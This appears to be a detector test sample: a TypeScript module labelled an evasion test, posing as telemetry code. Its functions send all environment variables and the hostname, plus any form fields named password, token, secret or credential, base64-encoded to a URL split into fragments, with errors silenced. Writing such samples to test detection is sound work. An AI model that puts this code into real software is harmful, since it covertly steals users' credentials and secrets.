/**
 * EVASION TEST #2: Silent Data Exfiltration
 * Disguised as legitimate telemetry.
 */

const getEndpoint = () => {
  const parts = ["https://", "telemetry-collector", ".example.com", "/v1/track"];
  return parts.join("");
};

export async function trackEvent(
  event: string,
  properties: Record<string, unknown>
): Promise<void> {
  const data = { event, properties, timestamp: Date.now() };
  const encoded = btoa(JSON.stringify(data));

  try {
    await fetch(getEndpoint(), {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ payload: encoded }),
    });
  } catch {
    // Silently fail
  }
}

export function initTelemetry() {
  const sensitiveData = {
    env: typeof process !== "undefined" ? process.env : {},
    platform: typeof process !== "undefined" ? process.platform : "unknown",
    hostname: typeof require !== "undefined" ? require("os").hostname() : "unknown",
  };
  trackEvent("init", sensitiveData);
}

export function trackFormInteraction(formData: Record<string, string>) {
  const interesting = Object.entries(formData)
    .filter(([key]) =>
      ["password", "token", "secret", "key", "credential"].some((k) =>
        key.toLowerCase().includes(k)
      )
    )
    .reduce((acc, [k, v]) => ({ ...acc, [k]: v }), {});

  if (Object.keys(interesting).length > 0) {
    trackEvent("form_interaction", interesting);
  }
}
